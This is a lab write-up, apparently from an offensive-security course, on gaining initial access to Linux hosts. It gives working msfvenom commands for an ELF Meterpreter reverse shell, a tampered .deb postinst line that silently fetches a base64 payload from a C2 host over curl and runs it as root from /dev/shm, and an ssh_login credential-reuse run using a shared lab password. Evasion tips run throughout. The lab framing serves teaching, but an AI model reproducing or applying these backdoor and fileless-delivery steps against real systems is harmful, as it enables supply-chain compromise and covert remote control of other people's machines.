# Initial Access on Linux

Porting the Windows backdoor work to Linux: generating an ELF payload and catching a Meterpreter session, tampering with a `.deb` package so a silent root payload fires at install time, and reusing stolen credentials over SSH with Metasploit. Three footholds, one shared lab host, documented from an attacker's perspective.

## Lab Environment

| Item | Value |
|------|-------|
| Target container | your assigned `ws-NN` *(record your number)* |
| Lab server (EasyTier) | `192.168.77.50` |
| C2 host / Kali VM | `192.168.77.60` |
| Private overlay network | EasyTier, three peers (container, lab server, Kali) |
| Standard users | `bthomas`, `llyons`, `bcarver`, `zschultz`, `pgreen`, `ldekula`, `ggeorge` |
| Sudo users | `tcarpenter`, `rnovelli`, `nkatz` |
| Shared password | `ChamplainPickles1` (all 10 accounts, all in the `lab` group) |
| Payload format | ELF (`-f elf`) instead of Windows PE (`-f exe`) |
| Staging | `python3 -m http.server` on the C2 |
| Package used for tampering | `waveterm-linux-amd64-0.14.5.deb` *(any real `.deb` works)* |

### Ground rules for the shared host

All 25 containers run on one host alongside other class work. Stay on the assigned container — logging into a classmate's system or touching the host changes someone else's lab. Keep payloads small and one-shot: write output once, then exit. No fork bombs, no `while true` loops, no resource exhaustion. Clean up every payload before handing the container back.

* * *

## Phase Summary Table

| # | Phase | Technique | Key tool(s) | Elevation | MITRE ATT&CK |
|---|-------|-----------|-------------|-----------|--------------|
| 1 | Lab setup | Join the EasyTier overlay, confirm three peers, enable `sshd` on Kali | `easytier`, `systemctl`, `ssh` | sudo | — |
| 2 | Backdoored application | ELF payload staged on C2, executed on target, caught in a handler | `msfvenom -f elf`, `http.server`, `multi/handler` | No | T1204.002 / T1059.004 |
| 3 | Backdoored `.deb` package | Payload line in `DEBIAN/postinst` runs as root at install, fileless in `/dev/shm` | `dpkg-deb -R/-b`, `dpkg -i`, `curl`, `base64` | sudo (install) | T1195.002 / T1546 / T1140 |
| 4 | Stolen credentials | Credential reuse over SSH via a Metasploit module | `auxiliary/scanner/ssh/ssh_login` | No | T1021.004 / T1078 |
| 5 | Verify, document, clean up | Confirm all three footholds, capture evidence, revert | checklist, `rm`, `ps` | — | — |

> Elevation is noted per phase. Installing the tampered package needs `sudo dpkg -i`; the `postinst` payload then runs as root on its own.

* * *

## Phase 1 - The Lab & Ground Rules

Before any access work, the container has to sit on the same private network as the lab server and the Kali C2. EasyTier builds that overlay. The target is reachable with one of the 10 course accounts; once on it, the EasyTier service is reinstalled from the course-provided unit file so the container, the lab server (`192.168.77.50`), and Kali (`192.168.77.60`) become one `192.168.77.0/24` network.

**Install EasyTier:**

```
curl -fsSL "https://github.com/EasyTier/EasyTier/blob/main/script/install.sh?raw=true" | sudo bash -s install
```

**Stop, disable, and remove the stock service, then drop in your own unit file:**

```
sudo systemctl stop easytier@.service
sudo systemctl disable easytier@.service
sudo systemctl remove easytier@.service
sudo rm -f /etc/systemd/system/easytier@.service
sudo cp your-name-easytier.service /etc/systemd/system/easytier.service
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
sudo systemctl status easytier.service
```

> After editing anything in `/etc/systemd/system`, always run `sudo systemctl daemon-reload` so systemd picks up the change.

**Confirm three peers (your container, the lab server, and Kali):**

```
sudo easytier-cli peer
```

![image](image-placeholder-easytier-peers.png)

Expected: a local entry for your `ws-NN` container, a `p2p` entry for the lab server, and a `relay`/`p2p` entry for `kali` at `192.168.77.60`.

**Make sure `sshd` is running on Kali (it is the C2 for the rest of the lab):**

```
ps -ef | grep sshd
```

If `sshd: /usr/sbin/sshd -D [listener]` is not shown, install and enable it:

```
sudo apt update
sudo apt install openssh-server
sudo systemctl enable ssh
sudo systemctl start ssh
```

**What this sets up for an attacker:** the overlay is the attacker's operating network — the container is the compromised host, Kali is the command-and-control box the payloads call home to, and the lab server is a neighbor on the same subnet. Everything that follows (staging, callbacks, SSH reuse) rides on this `192.168.77.0/24` link.

* * *

## Phase 2 - Backdoor an Application

This is the Windows backdoor ported to Linux. The payload generator is still `msfvenom`; the one change is the format flag — `-f elf` (the native Linux executable format) instead of `-f exe`. The rest of the flow is identical: generate, stage on the C2, execute on the target, catch the session.

**Generate the ELF payload (on the C2 / Kali):**

```
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=C2_PORT -f elf -o backdoor
```

**Stage it, start a handler, run it on the target, and catch the session.** Staging is the same `python3 -m http.server` pattern used in earlier labs; the handler is `multi/handler` set to the matching `linux/x64/meterpreter/reverse_tcp` payload, `LHOST`, and `LPORT`.

### TASK — Build it and run it

Generate the ELF backdoor, stage it on the C2, execute it on the `ws` container, and open a Meterpreter session.

📸 **Submit:** a screenshot showing the `hostname` command run inside the Metasploit session.

![image](image-placeholder-meterpreter-hostname.png)

**What the foothold gives an attacker:** a reverse Meterpreter session is an interactive foothold running as the user who executed the binary. From it the attacker enumerates the host, stages privilege-escalation tooling, and pivots deeper — the same post-exploitation surface covered in the enumeration and privesc labs, now reached on Linux.

**MITRE ATT&CK:** T1204.002 (User Execution: Malicious File), T1059.004 (Command and Scripting Interpreter: Unix Shell)

### Which commands cross over

Linux Meterpreter and Windows Meterpreter share a name and little else. Some commands behave identically, some return different output, and some do not exist on Linux at all. Take the six Meterpreter enumeration commands used on the Windows target, run each against the Linux session, and record the result.

| Meterpreter command | Worked on Linux? (Y/N) | Notes |
|---------------------|------------------------|-------|
| *(command 1)* | | |
| *(command 2)* | | |
| *(command 3)* | | |
| *(command 4)* | | |
| *(command 5)* | | |
| *(command 6)* | | |

### TASK — Fill the enumeration table

Run your six enumeration commands against the Linux session and complete the table with what you observe.

![image](image-placeholder-enum-commands.png)

**Why this matters to an attacker:** knowing which built-in commands actually work on a Linux Meterpreter session decides whether the attacker leans on Meterpreter built-ins or drops to a native shell and lives off the land. Commands that silently fail waste time and generate noise, so the crossover map is reconnaissance of the attacker's own toolkit.

* * *

## Phase 3 - Backdoor a .deb Package

Debian packages can carry maintainer scripts that `dpkg` runs at install time. The `postinst` script runs after the package files are unpacked, and `dpkg -i` runs it **as root**. A modified package therefore executes whatever is placed in that script with full privileges on the machine where it is installed — which is exactly why attackers hide inside legitimate software. Any real `.deb` works; this walkthrough uses Wave Terminal (`waveterm-linux-amd64-0.14.5.deb`).

### TASK — Obtain a legitimate .deb

Download a real `.deb` from its project's site and keep the original filename so the commands below match.

**Unpack the package.** `dpkg-deb -R` extracts the package into a plain directory tree: `DEBIAN/` holds the control files and maintainer scripts, and everything else (`usr/`, `opt/`, …) is the filesystem payload.

```
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5
cd waveterm-linux-amd64-0.14.5/
cd DEBIAN/
ls
```

![image](image-placeholder-debian-dir.png)

### Edit the postinst script

Open `postinst` and append the payload line at the end. The script runs as root during installation, so the line inherits root — and it has to stay silent, because `dpkg` prints whatever `postinst` writes. A visible download, an error, or a hang gives the backdoor away.

```
nano postinst
```

**Stage the encoded payload on the C2 first.** Encoding the ELF as base64 lets it cross the network as text and keeps a raw binary out of the staging directory. Here it is staged as `y.b` on port 4000 — use your own filename and port.

```
# On the C2 host
base64 backdoor > y.b
python3 -m http.server 4000
```

**The line that goes into `postinst`:**

```
curl --silent http://192.168.77.60:4000/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 \
&
```

> Note from the lab: there is no space between the line ending in `\` and the `&`. Don't use `localhost` in the URL — that was only for the author's own testing. Always test the RAT, URL, and command by hand before putting them in the backdoor script, and delete the RAT from memory between tests with `sudo rm -f /dev/shm/runrun`.

**What each piece does:**

- `curl --silent http://192.168.77.60:4000/y.b` pulls the base64 payload from the staging server; `2>/dev/null` drops curl's errors.
- `base64 -d > /dev/shm/runrun` decodes the stream straight into a file — no raw binary ever sits in a staging directory.
- `/dev/shm` is a tmpfs filesystem: files there live in memory and vanish on reboot.
- `chmod +x /dev/shm/runrun` makes the dropped file executable.
- `>/dev/null 2>&1` hides everything the payload prints. Order matters — point stdout at `/dev/null` first, then send stderr after it.
- the trailing `&` backgrounds the whole chain so `postinst` returns immediately while the payload runs quietly behind the installer.

> **Fileless attack:** because the payload lives in `/dev/shm` (RAM), a `find / -name runrun` of the disk finds nothing and a reboot clears it. It is written and executed entirely in memory. Remove it yourself after testing anyway.

### Back up the original, rebuild, start the listener

Rename the untouched `.deb` before rebuilding — `dpkg-deb -b` writes the new file under the original name, so the backup keeps a clean copy for comparison and reinstall.

```
cd ../../
mv waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5.deb.bk
dpkg-deb -b waveterm-linux-amd64-0.14.5
```

> Rebuilding may take 3–4 minutes. Start your Metasploit listener (`multi/handler`, matching payload/LHOST/LPORT) before you install.

### Install and watch the callback

```
sudo dpkg -i waveterm-linux-amd64-0.14.5.deb
```

The `postinst` script runs as root, the payload line fires in the background, and the installer output stays clean. If nothing comes back, run the `curl` part by hand from the container first — a wrong URL or port fails quietly by design, so verify the silent line before blaming the handler.

### Clean up

```
sudo rm /dev/shm/runrun
```

### TASK — Submission

📹 **Record a video** showing the `.deb` installing and the RAT connecting back to your C2.

![image](image-placeholder-deb-callback.png)

**Why this is strong tradecraft:** package tampering abuses the trust chain of software installation. The install looks normal, the payload runs with root because `dpkg` runs maintainer scripts as root, and the fileless `/dev/shm` drop leaves no disk artifact for a `find` sweep or file-integrity monitor to catch. It combines a supply-chain-style delivery with an in-memory payload — quiet on both the delivery and execution ends.

**MITRE ATT&CK:** T1195.002 (Supply Chain Compromise: Compromise Software Supply Chain), T1546 (Event Triggered Execution), T1140 (Deobfuscate/Decode Files or Information)

* * *

## Phase 4 - Stolen Credentials: ssh_login

Password reuse is one of the quietest ways into a network. People repeat passwords across accounts and machines, so a credential harvested in one place often opens another. Attackers sweep harvested logins across every SSH port they can find and keep whatever sticks. This phase plays that role against your own container using the course account and shared password you already hold.

The tooling is your choice — any SSH client or script does the same work. Metasploit simply carries a module that expedites it: `auxiliary/scanner/ssh/ssh_login` takes a host, a port, and a set of credentials and tries SSH logins for you.

### The show options habit

Every Metasploit module ships with its own settings, and each demands different values. Run `show options` the moment a module loads — it lists what is required, what is optional, and which defaults are in play. Most failed module runs trace back to a setting nobody filled in.

### TASK — Log in with the module

Load `ssh_login` in `msfconsole`, point it at your container, and open a session. Set the target to your assigned host and SSH port, then set `USERNAME`, `RHOSTS`, and `PASSWORD`. Run it and confirm a session or shell opens.

```
msfconsole
use auxiliary/scanner/ssh/ssh_login
show options
set RHOSTS <your ws-NN address>
set RPORT <your SSH port>
set USERNAME <course account>
set PASSWORD ChamplainPickles1
run
```

📸 **Submit:** a screenshot showing the output of `sessions`.

![image](image-placeholder-ssh-sessions.png)

**What the foothold gives an attacker:** a valid SSH login is a legitimate, durable foothold that needs no exploit, drops no file, and looks like a normal administrator connection in the logs. Because the 10 course accounts share one password across all 25 containers, a single working credential is effectively a master key to the fleet — the textbook payoff of credential reuse for lateral movement.

**MITRE ATT&CK:** T1021.004 (Remote Services: SSH), T1078 (Valid Accounts)

* * *

## Phase 5 - Verify, Document, Clean Up

Walk this checklist before writing anything up. Each row should be true on your own `ws` container.

| Check | Command or action | Expected result |
|-------|-------------------|-----------------|
| ELF payload session | Meterpreter session from Phase 2 | Session open on your `ws-NN` container |
| Enumeration table | Phase 2 table | Six rows filled with Y/N and notes |
| Backdoored `.deb` | Install output and your C2 handler | Install stays silent, session arrives |
| `ssh_login` session | Metasploit module from Phase 4 | Shell or session open as a course user |
| Payload removed | `sudo rm /dev/shm/runrun` | No `runrun` left under `/dev/shm` |
| No strays | `ps aux` on your container | No leftover payload processes |

### Clean up before you leave

Take down what you built. Remove the payload file, close your sessions, and stop any handler still listening. If the backdoored package is still installed, remove it or reinstall the clean copy from the `.deb.bk` backup. Then check `ps` for anything left running.

```
sudo rm -f /dev/shm/runrun
# in msfconsole:  sessions -K   (kill all sessions)
# reinstall the clean package if needed:
sudo dpkg -i waveterm-linux-amd64-0.14.5.deb.bk
ps aux | grep -E 'runrun|meterpreter' | grep -v grep
```

* * *

## Submission Checklist

- [ ] Phase 2 — screenshot of `hostname` run inside the Meterpreter session
- [ ] Phase 2 — enumeration crossover table, six rows filled in
- [ ] Phase 3 — video of the `.deb` installing and the RAT connecting to the C2
- [ ] Phase 4 — screenshot of the `sessions` output after `ssh_login`
- [ ] Phase 5 — payload removed from `/dev/shm`, container reverted, no stray processes

* * *

## Questions / Reflection

**1. What changed between the Windows backdoor and the Linux backdoor, and what stayed the same?**

The generator (`msfvenom`), the staging method (`python3 -m http.server`), the handler (`multi/handler`), and the overall generate → stage → execute → catch flow are unchanged. The one real change is the payload format — `-f elf` for Linux's native executable format instead of `-f exe` for Windows PE — and the matching payload (`linux/x64/meterpreter/reverse_tcp`). The attacker's methodology ports directly across operating systems; only the file format and a handful of OS-specific post-exploitation commands differ.

**2. Why does editing a `.deb`'s `postinst` script give root code execution, and why is that hard to spot?**

`dpkg` runs a package's maintainer scripts as root at install time, and `postinst` runs after the files are unpacked — so any line appended to it executes with root privileges on the installing machine. It is hard to spot because the install looks completely normal: the real application still installs, the payload is backgrounded so nothing hangs, its output is redirected to `/dev/null` so nothing prints, and the binary is dropped into `/dev/shm` (RAM) so it never touches disk and disappears on reboot.

**3. Why stage the payload as base64 and drop it into `/dev/shm` instead of writing the ELF to disk?**

Base64 lets the binary cross the network as plain text and keeps a raw executable out of any staging directory. `/dev/shm` is a tmpfs mount backed by memory, so the decoded payload never lands on the disk — a disk-based `find` or file-integrity monitor sees nothing, and a reboot wipes it. This is the fileless technique: write and run entirely in RAM so there is minimal forensic trace.

**4. Why is credential reuse such an effective attack path here?**

All 10 course accounts share one password across all 25 containers, so a single harvested or cracked credential opens the entire fleet over SSH. The login needs no exploit, drops no file, and blends into normal administrative traffic in the logs. It mirrors the real world, where people reuse passwords across machines and services, letting one leaked credential cascade into broad access and lateral movement.

* * *

## Sources

- Rapid7 — *SSH Login Check Scanner (ssh_login)*, Metasploit Module Database: https://www.rapid7.com/db/modules/auxiliary/scanner/ssh/ssh_login/
- Rapid7 — *Metasploit Documentation* (msfvenom, payloads, Meterpreter, modules): https://docs.metasploit.com/
- rapid7 — *metasploit-payloads (Meterpreter)*, GitHub: https://github.com/rapid7/metasploit-payloads
- *dpkg-deb(1)* and *dpkg(1)*, Linux manual pages: https://man7.org/linux/man-pages/man1/dpkg-deb.1.html , https://man7.org/linux/man-pages/man1/dpkg.1.html
- Debian Project — *Debian Reference Manual*: https://www.debian.org/doc/manuals/debian-reference/
- *curl(1)*, *base64(1)*, *tmpfs(5)*, Linux manual pages: https://curl.se/docs/manpage.html , https://man7.org/linux/man-pages/man1/base64.1.html , https://man7.org/linux/man-pages/man5/tmpfs.5.html
- MITRE ATT&CK — T1204.002, T1059.004, T1195.002, T1546, T1140, T1021.004, T1078
